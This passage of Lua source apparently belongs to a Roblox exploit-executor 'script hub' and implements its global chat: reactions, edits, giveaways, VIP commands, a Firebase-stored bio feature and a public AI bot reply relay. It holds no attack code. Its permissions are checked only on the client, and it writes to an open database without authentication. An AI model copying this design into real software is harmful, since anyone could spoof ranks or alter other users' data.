			if menuPopup then
				menuPopup:Destroy()
				menuPopup = nil
			end
		end

		local byId = {} -- message id -> record (used for edits)

		local function renderRec(rec)
			local rankColor = Library.GetCardColor(rec.username) or theme.AccentLight
			local rankText = rec.rank
			if rec.rank == "OWNER" then
				-- OWNER / CO OWNER: RGB (rainbow) title, redrawn ~7x per second by the loop below
				rankColor = Color3.fromHSV((os.clock() * 0.35) % 1, 0.9, 1)
				if Library.IsCoOwner and Library.IsCoOwner(rec.username) then
					rankText = "CO OWNER"
				end
				if not rec._rgb then
					rec._rgb = true
					component._rgbRecs = component._rgbRecs or {}
					table.insert(component._rgbRecs, rec)
					if not component._rgbLoop then
						component._rgbLoop = true
						task.spawn(function()
							while list.Parent do
								task.wait(0.15)
								local alive = {}
								for _, r in ipairs(component._rgbRecs) do
									if r.label and r.label.Parent then
										table.insert(alive, r)
										pcall(component._render, r)
									end
								end
								component._rgbRecs = alive
							end
						end)
					end
				end
			end
			local nameColor = rec.isSelf and theme.Success or theme.Text
			-- VIP perk: crown badge + hot-pink display name in Global Chat
			local isVipMsg = rec.rank == "VIP"
			if isVipMsg then
				nameColor = rankColor
			end
			local prefix = rec.rank ~= "" and ('%s<font color="#%s"><b>[%s]</b></font> '):format(isVipMsg and "👑 " or "", rankColor:ToHex(), rankText) or ""
			if rec.nameColor then
				local okC, c = pcall(Color3.fromHex, rec.nameColor)
				if okC then
					nameColor = c
				end
			end
			if rec.title then
				prefix = prefix .. ('<font color="#%s"><b>[%s]</b></font> '):format(rankColor:ToHex(), esc(rec.title))
			end
			local quote = ""
			if rec.reply then
				quote = ('<font color="#%s">↪ <b>%s</b>: %s</font>\n'):format(theme.SubText:ToHex(), esc(rec.reply.name), esc(rec.reply.t))
			end
			-- @mentions are colored; reactions are listed under the message
			local body = (esc(rec.text):gsub("@([%w_]+)", '<font color="#' .. theme.AccentLight:ToHex() .. '">@%1</font>'))
			local rxLine = ""
			if rec.reactions then
				local parts = {}
				for _, e in ipairs(Library.RxOrder) do
					local n = 0
					for _ in pairs(rec.reactions[e] or {}) do
						n += 1
					end
					if n > 0 then
						table.insert(parts, e .. " " .. n)
					end
				end
				if #parts > 0 then
					rxLine = ('\n<font color="#%s">%s</font>'):format(theme.SubText:ToHex(), table.concat(parts, "   "))
				end
			end
			local edited = rec.edited and (' <font color="#%s">(edited)</font>'):format(theme.SubText:ToHex()) or ""
			rec.label.Text = ('%s%s<font color="#%s"><b>%s</b></font> <font color="#%s">@%s</font>: %s%s'):format(
				quote,
				prefix,
				nameColor:ToHex(),
				esc(rec.display),
				theme.SubText:ToHex(),
				esc(rec.username),
				body,
				edited .. rxLine
			)
		end

		component._render = renderRec

		local function showMenu(obj, rec)
			closeCopy()
			if not obj.Parent then
				return
			end
			local items = {} -- { label, width, function }
			if rec.id and component.OnReply then
				table.insert(items, { "REPLY", 50, function() component.OnReply(rec) end })
			end
			if rec.isSelf and rec.id and component.OnEdit then
				table.insert(items, { "EDIT", 44, function() component.OnEdit(rec) end })
			end
			if not rec.isSelf and component.OnBio and (rec.rank == "VIP" or rec.rank == "OWNER" or rec.rank == "ADMIN") then
				table.insert(items, { "BIO", 40, function() component.OnBio(rec) end })
			end
			table.insert(items, { "COPY", 46, function()
				local copy = setclipboard or toclipboard
				local ok = copy and pcall(copy, tostring(rec.text))
				tab.Window:Notify({
					Title = "Copy",
					Content = ok and "Message copied!" or tostring(rec.text),
					Type = ok and "Success" or "Info",
					Duration = ok and 2 or 6,
					Force = true,
				})
			end })
			if rec.id and component.OnReact then
				for _, emoji in ipairs(Library.RxOrder) do
					table.insert(items, { emoji, 28, function() component.OnReact(rec, emoji) end })
				end
			end

			local total = -4
			for _, item in ipairs(items) do
				total += item[2] + 4
			end
			local holder = create("Frame", {
				AnchorPoint = Vector2.new(1, 0.5),
				Position = UDim2.new(1, -4, 0.5, 0),
				Size = UDim2.fromOffset(total, 22),
				BackgroundTransparency = 1,
				ZIndex = 20,
				Parent = obj,
			})
			create("UIListLayout", {
				FillDirection = Enum.FillDirection.Horizontal,
				SortOrder = Enum.SortOrder.LayoutOrder,
				Padding = UDim.new(0, 4),
				Parent = holder,
			})
			for i, item in ipairs(items) do
				local btn = create("TextButton", {
					LayoutOrder = i,
					Size = UDim2.fromOffset(item[2], 22),
					BackgroundColor3 = theme.Accent,
					AutoButtonColor = true,
					Text = item[1],
					TextColor3 = theme.Text,
					Font = Enum.Font.GothamBold,
					TextSize = item[2] == 28 and 13 or 11,
					BorderSizePixel = 0,
					ZIndex = 21,
					Parent = holder,
				})
				addCorner(btn, 6)
				btn.Activated:Connect(function()
					closeCopy()
					item[3]()
				end)
			end
			menuPopup = holder
			task.delay(4, function()
				if menuPopup == holder then
					closeCopy()
				end
			end)
		end

		-- swipe right (>70px, mostly horizontal) = reply, hold ~0.45s = menu
		local function attachInput(obj, rec)
			obj.InputBegan:Connect(function(input)
				local t = input.UserInputType
				if t ~= Enum.UserInputType.Touch and t ~= Enum.UserInputType.MouseButton1 then
					return
				end
				local startPos = input.Position
				local done = false
				local conn
				conn = input.Changed:Connect(function()
					if done then
						return
					end
					local state = input.UserInputState
					if state == Enum.UserInputState.End or state == Enum.UserInputState.Cancel then
						done = true
						conn:Disconnect()
						return
					end
					local d = input.Position - startPos
					if d.X > 70 and math.abs(d.Y) < 30 and rec.id and component.OnReply then
						done = true
						conn:Disconnect()
						closeCopy()
						component.OnReply(rec)
					end
				end)
				task.delay(0.45, function()
					if done or not obj.Parent or input.UserInputState == Enum.UserInputState.End then
						return
					end
					if (input.Position - startPos).Magnitude > 12 then
						return -- finger moved = the person is scrolling / swiping, not long-pressing
					end
					showMenu(obj, rec)
				end)
			end)
		end

		-- opts (optional): { id = "message id", reply = { name = "...", t = "quoted text" } }
		function component:AddMessage(rank, display, username, text, isSelf, opts)
			lineCounter += 1
			opts = opts or {}
			local rec = {
				id = opts.id,
				rank = rank,
				display = display,
				username = username,
				text = text,
				isSelf = isSelf,
				reply = opts.reply,
				nameColor = opts.nameColor,
				title = opts.title,
				mention = opts.mention,
			}
			rec.label = create("TextLabel", {
				LayoutOrder = lineCounter,
				Size = UDim2.new(1, -6, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundTransparency = 1,
				RichText = true,
				Text = "",
				TextColor3 = theme.Text,
				Font = Enum.Font.Gotham,
				TextSize = 12,
				TextWrapped = true,
				TextXAlignment = Enum.TextXAlignment.Left,
				TextYAlignment = Enum.TextYAlignment.Top,
				Parent = list,
			})
			renderRec(rec)
			if rec.mention then
				rec.label.BackgroundColor3 = theme.Warning
				rec.label.BackgroundTransparency = 0.8
			end
			if rec.id then
				byId[rec.id] = rec
			end
			attachInput(rec.label, rec)

			-- keep memory low: remove the oldest lines
			local lines = {}
			for _, child in ipairs(list:GetChildren()) do
				if child:IsA("TextLabel") then
					table.insert(lines, child)
				end
			end
			table.sort(lines, function(a, b)
				return a.LayoutOrder < b.LayoutOrder
			end)
			for i = 1, #lines - CHAT_MAX_LINES do
				lines[i]:Destroy()
			end

			task.defer(function()
				if list.Parent then
					list.CanvasPosition = Vector2.new(0, list.AbsoluteCanvasSize.Y)
				end
			end)
		end

		-- Reactions. exact=false: tapping the same emoji again removes it. exact=true: set to emoji
		-- (nil/"" = none), used for reactions coming from other users. One reaction per user.
		function component:SetReaction(id, username, emoji, exact)
			local rec = byId[id]
			if not rec or not rec.label.Parent then
				return ""
			end
			local key = string.lower(tostring(username))
			rec.reactions = rec.reactions or {}
			local prev
			for e, set in pairs(rec.reactions) do
				if set[key] then
					prev = e
					set[key] = nil
				end
			end
			local final = ""
			if emoji and emoji ~= "" and (exact or emoji ~= prev) then
				rec.reactions[emoji] = rec.reactions[emoji] or {}
				rec.reactions[emoji][key] = true
				final = emoji
			end
			renderRec(rec)
			return final, rec.isSelf
		end

		-- Edit a message. Only the original sender can edit it (name must match).
		function component:EditMessage(id, newText, byUser)
			local rec = byId[id]
			if not rec or not rec.label.Parent then
				return false
			end
			if string.lower(tostring(byUser)) ~= string.lower(tostring(rec.username)) then
				return false
			end
			rec.text = newText
			rec.edited = true
			renderRec(rec)
			return true
		end

		-- Messages written by the hub itself. They always show the sender name "SERVER".
		function component:AddSystem(text, kind)
			lineCounter += 1
			local gold = Color3.fromRGB(255, 200, 40)
			local textColor = kind == "promo" and theme.AccentLight or theme.Text
			local sysLabel = create("TextLabel", {
				LayoutOrder = lineCounter,
				Size = UDim2.new(1, -6, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundTransparency = 1,
				RichText = true,
				Text = ('<font color="#%s"><b>SERVER</b></font>: <font color="#%s">%s</font>'):format(
					gold:ToHex(),
					textColor:ToHex(),
					esc(text)
				),
				TextColor3 = theme.Text,
				Font = Enum.Font.Gotham,
				TextSize = 12,
				TextWrapped = true,
				TextXAlignment = Enum.TextXAlignment.Left,
				TextYAlignment = Enum.TextYAlignment.Top,
				Parent = list,
			})
			attachInput(sysLabel, { text = text, label = sysLabel })
			task.defer(function()
				if list.Parent then
					list.CanvasPosition = Vector2.new(0, list.AbsoluteCanvasSize.Y)
				end
			end)
		end

		function component:Clear()
			byId = {}
			for _, child in ipairs(list:GetChildren()) do
				if not child:IsA("UIListLayout") then
					child:Destroy()
				end
			end
		end

		-- Giveaway announcement inside the chat, with a Join button and a live countdown
		function component:AddGiveaway(host, rank, endsAt, onJoin, alreadyJoined)
			lineCounter += 1
			local gold = Color3.fromRGB(255, 200, 40)
			local box = create("Frame", {
				LayoutOrder = lineCounter,
				Size = UDim2.new(1, -6, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundColor3 = theme.SurfaceLight,
				BorderSizePixel = 0,
				Parent = list,
			})
			addCorner(box, 8)
			addStroke(box, gold, 1.5, 0)
			addPadding(box, 8, 8, 8, 8)
			create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4), Parent = box })

			local function line(order, text, size, color, font)
				return create("TextLabel", {
					LayoutOrder = order,
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundTransparency = 1,
					Text = text,
					TextColor3 = color,
					Font = font,
					TextSize = size,
					TextWrapped = true,
					TextXAlignment = Enum.TextXAlignment.Left,
					Parent = box,
				})
			end
			line(1, "🎁 GIVEAWAY HAPPENING!", 13, gold, Enum.Font.GothamBold)
			line(2, "Hosted by [ " .. tostring(rank) .. " ] " .. tostring(host) .. "  •  Prize: 💎 PREMIUM Title", 11, theme.Text, Enum.Font.Gotham)
			local countdown = line(3, "", 11, theme.AccentLight, Enum.Font.GothamMedium)

			local joinBtn
			if onJoin then
				joinBtn = create("TextButton", {
					LayoutOrder = 4,
					Size = UDim2.new(1, 0, 0, 30),
					BackgroundColor3 = theme.Accent,
					AutoButtonColor = false,
					Text = alreadyJoined and "✅ PARTICIPATED" or "PARTICIPATE",
					TextColor3 = theme.Text,
					Font = Enum.Font.GothamBold,
					TextSize = 12,
					BorderSizePixel = 0,
					Parent = box,
				})
				addCorner(joinBtn, 8)
				tab.Window:_AddButtonFx(joinBtn, theme.Accent, theme.AccentLight)
				joinBtn.Activated:Connect(onJoin)
			end

			local entry = { Joined = alreadyJoined == true }
			function entry.SetState(status)
				if not joinBtn or not joinBtn.Parent then
					return
				end
				if status == "joining" then
					joinBtn.Text = "Participating..."
				elseif status == "joined" then
					entry.Joined = true
					joinBtn.Text = "✅ PARTICIPATED! PREMIUM unlocked"
				elseif not entry.Joined then
					joinBtn.Text = "PARTICIPATE"
				end
			end

			task.spawn(function()
				while box.Parent and os.clock() < endsAt do
					local left = math.ceil(endsAt - os.clock())
					countdown.Text = ("Ends in %d:%02d"):format(left // 60, left % 60)
					task.wait(0.5)
				end
				if box.Parent then
					countdown.Text = "Giveaway ended"
					if joinBtn and not entry.Joined then
						joinBtn.Text = "Ended"
						joinBtn.BackgroundColor3 = theme.SurfaceLight
					end
				end
			end)

			task.defer(function()
				if list.Parent then
					list.CanvasPosition = Vector2.new(0, list.AbsoluteCanvasSize.Y)
				end
			end)
			return entry
		end

		return component
	end)

	-- Tab ---------------------------------------------------------------------------------------
	local chatTab = Loader:CreateTab("Global Chat")
	chatTab:CreateSection({ Text = "Global Chat" })
	local chatStat = chatTab:CreateStat({ Name = "Status", Value = "Connecting..." })
	local log = chatTab:CreateChatLog({ Height = 200 })
	Library.ChatLog = log -- lets the admin/giveaway system post into the chat
	local input
	local replyTo, editing -- message being replied to / edited
	local ctxPara, refreshCtx

	local function clean(text)
		text = tostring(text or "")
		text = text:gsub("[%c]", " ")
		text = text:gsub("^%s+", ""):gsub("%s+$", "")
		return string.sub(text, 1, CHAT_MAX_LEN)
	end

	-- reply info that came over the network: only plain short strings are accepted
	local function cleanRp(rp)
		if type(rp) ~= "table" or type(rp.id) ~= "string" then
			return nil
		end
		local name = string.sub(tostring(rp.name or "?"):gsub("[%c]", " "), 1, 30)
		local t = string.sub(tostring(rp.t or ""):gsub("[%c]", " "), 1, 60)
		return { id = string.sub(rp.id, 1, 80), name = name, t = t }
	end

	-- SERVER messages. The TEXT is built on every client from a fixed template (only the username
	-- comes from the message), so nobody can send fake text through these.
	local PROMO_TEXT = "JOIN VÆLOR DISCORD SERVER TO GET VIP TITLE"
	local PROMO_EVERY = 300 -- 5 minutes
	local SYS_TEXT = {
		join = function(name)
			local rank = Library.GetCardTitle(name)
			if rank == "OWNER" or rank == "ADMIN" then
				return rank .. " " .. name .. " JOINED THE SERVER‼️"
			elseif rank == "VIP" then
				return "👑 VIP " .. name .. " JOINED THE SERVER"
			end
			return name .. " JOINED VÆLOR CHAT"
		end,
		gw = function(name)
			return name .. " PARTICIPATED IN GIVEAWAY"
		end,
	}

	-- Library.PostSystem("join" | "gw"): shows the line for you and sends it to everyone's chat
	function Library.PostSystem(kind)
		local build = SYS_TEXT[kind]
		if not build or not httpRequest then
			return
		end
		local text = build(LocalPlayer.Name)
		local nonce = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		seen[nonce] = true
		log:AddSystem(text)
		task.spawn(function()
			pcall(httpRequest, {
				Url = CHAT_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "text/plain" },
				Body = InfoHttp:JSONEncode({
					n = nonce,
					uid = LocalPlayer.UserId,
					name = LocalPlayer.Name,
					display = LocalPlayer.DisplayName,
					sys = kind,
					msg = text, -- older hub versions just show this as a normal line
				}),
			})
		end)
	end

	-- AI BOT -------------------------------------------------------------------------------------
	-- Each client answers ONLY its own user's messages (so there is exactly one reply per message,
	-- no duplicates and no bot-to-bot loops). The reply is posted to the chat as "VÆLOR BOT".
	-- Uses the free keyless Pollinations text endpoint. NEVER put a private API key in this file:
	-- everyone who runs the hub can read it. For a paid model, point AI_URL at your own proxy.
	local AI_URL = "https://text.pollinations.ai/"
	local AI_NAME = "VÆLOR BOT"
	local AI_USER = "VAELOR_BOT"
	local AI_COOLDOWN = 2 -- seconds between bot replies for one user
	local AI_SYSTEM = "You are VAELOR BOT in a Roblox chat. Reply in the user's language (Hinglish ok). "
		.. "One very short line, max 80 characters, no markdown, no links."
	-- instant replies (no internet wait) for the most common messages
	local QUICK = {
		{ { "^hi+$", "^hello+$", "^hey+$", "^yo+$", "^hlo+$", "^helo+$", "^salam", "^assalam", "^namaste" }, { "Hey! 👋 Kaise ho?", "Hello! Welcome to VÆLOR 💜", "Yo! Kya haal hai?" } },
		{ { "kaise ho", "kese ho", "how are you", "how r u", "kya haal" }, { "Mast hu! Tum batao? 😎", "Badhiya! Tum kaise ho?", "All good! You?" } },
		{ { "^bye", "^gn$", "good night", "^cya" }, { "Bye! 👋 Phir milte hain", "Good night! 🌙", "See you! 💜" } },
		{ { "^thanks", "^thank you", "^thx", "^shukriya" }, { "Welcome! 💜", "Koi baat nahi 😄", "Anytime!" } },
		{ { "vip" }, { "VIP ke liye Discord join karo 👑, giveaway mein participate karke PREMIUM title jeeto 💎" } },
	}
	local function quickReply(text)
		local t = string.lower(text):gsub("[%p]", ""):gsub("^%s+", ""):gsub("%s+$", "")
		for _, group in ipairs(QUICK) do
			for _, pat in ipairs(group[1]) do
				if string.find(t, pat) and #t < 40 then
					return group[2][math.random(1, #group[2])]
				end
			end
		end
		return nil
	end
	local aiOn = true -- always on (no toggle any more)
	local aiLast = 0
	local aiBusy = false

	local function postBot(text, rp)
		text = clean(text)
		if text == "" then
			return
		end
		local nonce = "bot-" .. LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		seen[nonce] = true
		-- PUBLIC: the reply is shown here and sent to the shared chat, so every hub user sees it
		log:AddMessage("BOT", AI_NAME, AI_USER, text, false, { id = nonce, reply = rp })
		task.spawn(pcall, httpRequest, {
			Url = CHAT_URL,
			Method = "POST",
			Headers = { ["Content-Type"] = "text/plain" },
			Body = InfoHttp:JSONEncode({
				n = nonce,
				uid = 0,
				name = AI_USER,
				display = AI_NAME,
				msg = text,
				bot = true,
				rp = rp,
			}),
		})
	end

	local function askBot(userText, display, msgId, uname)
		if not aiOn or not httpRequest or os.clock() - aiLast < AI_COOLDOWN then
			return
		end
		if aiBusy and os.clock() - aiLast < 12 then
			return
		end
		aiLast = os.clock()
		local rp = { id = msgId, name = uname, t = string.sub(userText, 1, 60) }
		local quick = quickReply(userText)
		if quick then
			postBot(quick, rp)
			return
		end
		aiBusy = true
		local prompt = InfoHttp:UrlEncode(display .. ": " .. userText)
		local sys = InfoHttp:UrlEncode(AI_SYSTEM)
		local reply
		for _, model in ipairs({ "openai-fast", "openai" }) do
			local ok, res = pcall(httpRequest, {
				Url = AI_URL .. prompt .. "?model=" .. model .. "&system=" .. sys,
				Method = "GET",
			})
			if ok and type(res) == "table" and res.StatusCode == 200 and type(res.Body) == "string" then
				local r = res.Body:gsub("[%c]", " "):gsub("^%s+", ""):gsub("%s+$", "")
				if r ~= "" and #r < 600 then
					reply = r
					break
				end
			end
		end
		aiBusy = false
		if reply then
			postBot(reply, rp)
		end
	end

	-- VIP COMMANDS (hub-only perks, typed in the Global Chat box) --------------------------------
	-- /color  /title   -> everyone in the hub chat sees your custom name color / tag
	-- /shout  /confetti -> shows on every hub user's screen (60s cooldown, VIP/staff only)
	local VIP_CMDS = { vhelp = true, color = true, title = true, shout = true, confetti = true, me = true, bio = true }
	local COLORS = {
		red = "FF4D4D", blue = "4C8DFF", green = "3DDC84", purple = "A855F7", pink = "FF69B4",
		gold = "FFC83C", cyan = "22D3EE", orange = "FF8A3D", white = "FFFFFF",
	}
	local myNameColor = tostring(Config:Get("vipNameColor", "") or "")
	local myTitle = tostring(Config:Get("vipTitle", "") or "")
	local vxLast, vxRecv = -999, -999
	local VX_COOLDOWN = 60

	local function isVipRank(r)
		return r == "VIP" or r == "OWNER" or r == "ADMIN"
	end

	local function cleanHex(h)
		if type(h) == "string" and h:match("^%x%x%x%x%x%x$") then
			return h:upper()
		end
		return nil
	end

	local function cleanTitle(t)
		if type(t) ~= "string" then
			return nil
		end
		t = t:gsub("[%c<>]", ""):gsub("^%s+", ""):gsub("%s+$", "")
		t = string.sub(t, 1, 12)
		return t ~= "" and t or nil
	end

	local function vipNote(msg, kind)
		Loader:Notify({ Title = "VIP", Content = msg, Type = kind or "Info", Duration = 5, Force = true })
	end

	local function playConfetti()
		local parent
		local okH, hui = pcall(function() return gethui() end)
		if okH and typeof(hui) == "Instance" then
			parent = hui
		else
			parent = game:GetService("CoreGui")
		end
		local TS = game:GetService("TweenService")
		local gui = Instance.new("ScreenGui")
		gui.Name = "VaelorConfetti"
		gui.IgnoreGuiInset = true
		gui.ResetOnSpawn = false
		gui.DisplayOrder = 2147483000
		gui.Parent = parent
		local colors = {
			Color3.fromRGB(255, 77, 77), Color3.fromRGB(255, 200, 60), Color3.fromRGB(61, 220, 132),
			Color3.fromRGB(76, 141, 255), Color3.fromRGB(168, 85, 247), Color3.fromRGB(255, 105, 180),
		}
		for _ = 1, 45 do
			local p = Instance.new("Frame")
			local x = math.random()
			p.Size = UDim2.fromOffset(math.random(6, 11), math.random(6, 11))
			p.BackgroundColor3 = colors[math.random(#colors)]
			p.BorderSizePixel = 0
			p.Position = UDim2.new(x, 0, 0, -20)
			p.Rotation = math.random(0, 360)
			p.Parent = gui
			TS:Create(p, TweenInfo.new(math.random(20, 40) / 10, Enum.EasingStyle.Quad), {
				Position = UDim2.new(math.clamp(x + (math.random() - 0.5) * 0.2, 0, 1), 0, 1, 20),
				Rotation = p.Rotation + math.random(-360, 360),
				BackgroundTransparency = 0.6,
			}):Play()
		end
		task.delay(4.5, function()
			gui:Destroy()
		end)
	end

	-- shows a shout / confetti (own or from another VIP). Receivers also rate-limit (15s) against spam.
	local function showVx(kind, uname, display, text, isSelf)
		if not isSelf then
			if os.clock() - vxRecv < 15 then
				return
			end
			vxRecv = os.clock()
		end
		if kind == "shout" then
			Loader:Notify({ Title = "📢 " .. display .. " shouts", Content = text, Type = "Info", Duration = 7, Force = true })
			log:AddMessage(Library.GetCardTitle(uname), display, uname, "📢 " .. text, isSelf)
		elseif kind == "confetti" then
			pcall(playConfetti)
			log:AddMessage(Library.GetCardTitle(uname), display, uname, "🎉 threw confetti!", isSelf)
		end
	end

	local function postVx(kind, text)
		local nonce = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		seen[nonce] = true
		task.spawn(pcall, httpRequest, {
			Url = CHAT_URL,
			Method = "POST",
			Headers = { ["Content-Type"] = "text/plain" },
			Body = InfoHttp:JSONEncode({
				n = nonce,
				uid = LocalPlayer.UserId,
				name = LocalPlayer.Name,
				display = LocalPlayer.DisplayName,
				msg = text,
				vx = kind,
			}),
		})
	end

	-- CHAT SOUNDS (toggle in Global Chat): mention, VIP join, reaction on your message ------------
	local chatSoundsOn = true
	local lastChatSound = 0
	local CHAT_SOUNDS = {
		ping = "rbxasset://sounds/electronicpingshort.wav",
		pop = "rbxasset://sounds/switch.wav",
		vip = "rbxasset://sounds/victory.wav",
	}

	local function playChatSound(kind)
		if not chatSoundsOn or os.clock() - lastChatSound < 0.4 then
			return
		end
		lastChatSound = os.clock()
		pcall(function()
			local sd = Instance.new("Sound")
			sd.SoundId = CHAT_SOUNDS[kind] or CHAT_SOUNDS.ping
			sd.Volume = 0.6
			sd.Parent = game:GetService("SoundService")
			sd:Play()
			task.delay(3, function()
				sd:Destroy()
			end)
		end)
	end

	-- MENTIONS (@name / @everyone) -----------------------------------------------------------------
	local EVERYONE_COOLDOWN = 300 -- a VIP can ping @everyone once every 5 minutes (staff: unlimited)
	local everyoneLast, mentionRecv = -999, -999

	-- "me" if the text mentions you, "all" for @everyone, otherwise nil
	local function mentionKind(text)
		local me1 = string.lower(LocalPlayer.Name)
		local me2 = string.lower(LocalPlayer.DisplayName)
		local found
		for token in string.lower(text):gmatch("@([%w_]+)") do
			if token == me1 or token == me2 then
				return "me"
			elseif token == "everyone" then
				found = "all"
			end
		end
		return found
	end

	-- PROFILE BIO (/bio) ---------------------------------------------------------------------------
	-- Saved in the hub database; anyone can read it with the BIO button (hold a VIP's message).
	local BIO_URL = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app/bio/"

	local function cleanBio(t)
		t = tostring(t or ""):gsub("[%c<>]", " "):gsub("^%s+", ""):gsub("%s+$", "")
		return string.sub(t, 1, 80)
	end

	local function bioReq(method, uname, body)
		return pcall(httpRequest, {
			Url = BIO_URL .. string.lower(uname) .. ".json",
			Method = method,
			Headers = { ["Content-Type"] = "application/json" },
			Body = body and InfoHttp:JSONEncode(body) or nil,
		})
	end

	local function showBio(uname, own)
		local ok, res = bioReq("GET", uname)
		local text
		local failed = not (ok and type(res) == "table" and type(res.Body) == "string")
		if not failed and res.Body ~= "null" and res.Body ~= "" then
			local okJ, d = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
			if okJ and type(d) == "table" and type(d.t) == "string" then
				text = cleanBio(d.t)
			end
		end
		local content
		if failed then
			content = "Could not load the bio."
		elseif text and text ~= "" then
			content = text
		else
			content = own and "You have no bio yet. Set one with /bio <text>" or "No bio set."
		end
		Loader:Notify({ Title = "📝 @" .. uname, Content = content, Type = "Info", Duration = 6, Force = true })
	end

	local function saveBio(text)
		local ok, res = bioReq("PUT", LocalPlayer.Name, { t = text, u = os.time() })
		if ok and type(res) == "table" and res.StatusCode == 200 then
			vipNote("Bio saved. Others can see it with the BIO button on your messages.", "Success")
		else
			vipNote("Could not save the bio (database refused it).", "Warning")
		end
	end

	local function removeBio()
		local ok, res = bioReq("DELETE", LocalPlayer.Name)
		if ok and type(res) == "table" and res.StatusCode == 200 then
			vipNote("Bio removed.", "Success")
		else
			vipNote("Could not remove the bio.", "Warning")
		end
	end

	local function isReaction(e)
		for _, r in ipairs(Library.RxOrder) do
			if r == e then
				return true
			end
		end
		return false
	end

	-- returns handled (bool), and optionally a text that should be sent to the chat instead
	local function runVipCommand(text)
		local cmd, rest = text:match("^/(%S+)%s*(.*)$")
		if not cmd then
			return false
		end
		cmd = string.lower(cmd)
		if not VIP_CMDS[cmd] then
			return false
		end
		if not (Library.HasVipPerks and Library.HasVipPerks()) then
			vipNote("/" .. cmd .. " is a VIP command. Join the Discord to get VIP.", "Warning")
			return true
		end
		local lower = string.lower(rest)
		if cmd == "vhelp" then
			vipNote("/color <red|blue|green|purple|pink|gold|cyan|orange|white|#hex|off>  /title <text|off>  /shout <text>  /confetti  /bio <text|off>  /me <text>\nReact: hold a message > 👍🔥😂❤️  •  @name / @everyone to ping")
		elseif cmd == "color" then
			if lower == "" or lower == "off" then
				myNameColor = ""
				Config:Set("vipNameColor", "")
				vipNote("Name color reset.", "Success")
			else
				local hex = COLORS[lower] or cleanHex((rest:gsub("^#", "")))
				if not hex then
					vipNote("Use: red blue green purple pink gold cyan orange white, or #RRGGBB", "Warning")
				else
					myNameColor = hex
					Config:Set("vipNameColor", hex)
					vipNote("Name color set. Everyone sees it in Global Chat.", "Success")
				end
			end
		elseif cmd == "title" then
			if lower == "" or lower == "off" then
				myTitle = ""
				Config:Set("vipTitle", "")
				vipNote("Title removed.", "Success")
			else
				local t = cleanTitle(rest)
				myTitle = t or ""
				Config:Set("vipTitle", myTitle)
				vipNote(t and ("Title set: [" .. t .. "]") or "Invalid title.", t and "Success" or "Warning")
			end
		elseif cmd == "shout" or cmd == "confetti" then
			local left = VX_COOLDOWN - (os.clock() - vxLast)
			if cmd == "shout" and rest == "" then
				vipNote("Use: /shout <text>", "Warning")
			elseif Library.MutedSet[string.lower(LocalPlayer.Name)] then
				vipNote("You are muted by an admin.", "Warning")
			elseif not httpRequest then
				vipNote("Your executor has no HTTP support.", "Warning")
			elseif left > 0 then
				vipNote("Wait " .. math.ceil(left) .. "s before using /shout or /confetti again.", "Warning")
			else
				vxLast = os.clock()
				local t = cmd == "shout" and clean(rest) or "🎉 threw confetti!"
				postVx(cmd, t)
				showVx(cmd, LocalPlayer.Name, LocalPlayer.DisplayName, t, true)
			end
		elseif cmd == "bio" then
			if lower == "" then
				task.spawn(showBio, LocalPlayer.Name, true)
			elseif lower == "off" then
				task.spawn(removeBio)
			elseif not httpRequest then
				vipNote("Your executor has no HTTP support.", "Warning")
			else
				task.spawn(saveBio, cleanBio(rest))
			end
		elseif cmd == "me" then
			if rest == "" then
				vipNote("Use: /me <text>", "Warning")
			else
				return true, "* " .. LocalPlayer.DisplayName .. " " .. rest
			end
		end
		return true
	end

	local function sendMessage(raw)
		local text = clean(raw)
		if text == "" then
			return
		end
		-- VIP commands (/vhelp, /speed, ...). /me turns into a normal chat line.
		if string.sub(text, 1, 1) == "/" and not editing then
			local handled, resend = runVipCommand(text)
			if handled then
				if input then
					input:SetText("")
				end
				if not resend then
					return
				end
				text = clean(resend)
			end
		end
		-- OWNER / ADMIN: a message that starts with / runs as an admin command (not sent to the chat)
		if string.sub(text, 1, 1) == "/" and Library.StaffCommandRunner and not editing then
			if input then
				input:SetText("")
			end
			task.spawn(function()
				local ok, err = pcall(Library.StaffCommandRunner, text)
				if not ok then
					Loader:Notify({
						Title = "Admin",
						Content = (tostring(err):gsub("^.-:%d+:%s*", "")),
						Type = "Error",
						Duration = 4,
						Force = true,
					})
				end
			end)
			return
		end
		if not httpRequest then
			error("Your executor has no HTTP support.")
		end
		if Library.MutedSet[string.lower(LocalPlayer.Name)] then
			error("You are muted by an admin.")
		end
		local rankNow = Library.GetCardTitle(LocalPlayer.Name)
		local isStaffNow = rankNow == "OWNER" or rankNow == "ADMIN"
		local baseCooldown = Library.ChatCooldown or CHAT_COOLDOWN
		-- VIP perk: half the chat cooldown / slow mode (staff stay at 0.5s)
		local cooldown = isStaffNow and 0.5 or (rankNow == "VIP" and baseCooldown * 0.5 or baseCooldown)
		if os.clock() - lastSent < cooldown then
			error("Slow mode: wait " .. tostring(cooldown) .. "s between messages.")
		end
		lastSent = os.clock()

		-- EDIT: replace the text of your own message for everyone
		if editing then
			local rec = editing
			editing = nil
			refreshCtx()
			if input then
				input:SetText("")
			end
			if rec.text == text then
				return
			end
			log:EditMessage(rec.id, text, LocalPlayer.Name)
			local enonce = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
			seen[enonce] = true
			task.spawn(pcall, httpRequest, {
				Url = CHAT_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "text/plain" },
				Body = InfoHttp:JSONEncode({
					n = enonce,
					uid = LocalPlayer.UserId,
					name = LocalPlayer.Name,
					display = LocalPlayer.DisplayName,
					msg = text,
					edit = rec.id,
				}),
			})
			return
		end

		-- @everyone: VIP only, once every 5 minutes (non-VIP: it is just plain text, nobody is pinged)
		if string.find(string.lower(text), "@everyone", 1, true) and isVipRank(rankNow) and not isStaffNow then
